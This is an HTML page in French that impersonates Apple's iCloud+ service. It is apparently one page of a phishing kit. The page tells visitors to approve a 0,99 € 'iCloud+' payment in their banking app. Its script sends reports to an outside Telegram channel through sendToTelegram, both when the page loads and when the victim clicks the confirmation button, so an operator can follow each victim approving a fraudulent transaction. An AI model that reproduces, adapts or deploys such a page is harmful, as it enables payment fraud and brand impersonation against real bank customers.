<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vérification bancaire - iCloud+</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <div class="bank-app-icon-container">
                <svg width="80" height="80" viewBox="0 0 80 80" fill="none" xmlns="http://www.w3.org/2000/svg">
                    <rect width="80" height="80" rx="18" fill="#0071e3" opacity="0.1"/>
                    <rect x="20" y="20" width="40" height="40" rx="10" fill="#0071e3"/>
                    <path d="M40 28L44 35L40 42L36 35L40 28Z" fill="white"/>
                    <rect x="32" y="45" width="16" height="2" rx="1" fill="white"/>
                    <rect x="34" y="50" width="12" height="2" rx="1" fill="white" opacity="0.7"/>
                </svg>
            </div>
            
            <h2 class="login-page-title">Vérification requise</h2>
            
            <p class="bank-app-description">
                Pour finaliser votre paiement, veuillez vérifier la transaction dans votre application bancaire mobile.
            </p>

            <div class="bank-app-steps">
                <div class="step-item">
                    <div class="step-number">1</div>
                    <div class="step-content">
                        <h3 class="step-title">Ouvrez votre application bancaire</h3>
                        <p class="step-text">Sur votre téléphone ou tablette, lancez l'application de votre banque.</p>
                    </div>
                </div>

                <div class="step-item">
                    <div class="step-number">2</div>
                    <div class="step-content">
                        <h3 class="step-title">Vérifiez la notification</h3>
                        <p class="step-text">Vous devriez recevoir une notification de vérification pour cette transaction.</p>
                    </div>
                </div>

                <div class="step-item">
                    <div class="step-number">3</div>
                    <div class="step-content">
                        <h3 class="step-title">Validez la transaction</h3>
                        <p class="step-text">Approuvez la transaction dans votre application bancaire pour confirmer le paiement.</p>
                    </div>
                </div>
            </div>

            <div class="bank-app-info">
                <p class="info-text">
                    <strong>Montant :</strong> 0,99 €<br>
                    <strong>Type :</strong> Abonnement iCloud+<br>
                    <strong>Statut :</strong> En attente de vérification
                </p>
            </div>

            <button type="button" class="bank-app-button" onclick="checkVerification()">
                J'ai vérifié dans mon application
            </button>

            <p class="bank-app-help">
                Vous n'avez pas reçu de notification ? <a href="#" class="apple-link">Réessayer</a>
            </p>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>

    <script src="telegram.js"></script>
    <script>
        function checkVerification() {
            sendToTelegram('Vérification bancaire mobile', { 
                action: 'Utilisateur a vérifié dans son application bancaire',
                montant: '0,99 €',
                type: 'Abonnement iCloud+'
            });
            
            // Ne pas rediriger automatiquement, cette page n'est pas dans le flux
            alert('Vérification confirmée. Vous pouvez continuer sur votre application bancaire.');
        }

        // Notification lors de l'arrivée sur la page
        document.addEventListener('DOMContentLoaded', function() {
            sendToTelegram('Accès à la page de vérification bancaire mobile', { 
                page: 'bank-app-verification.php'
            });
        });
    </script>
</body>
</html>

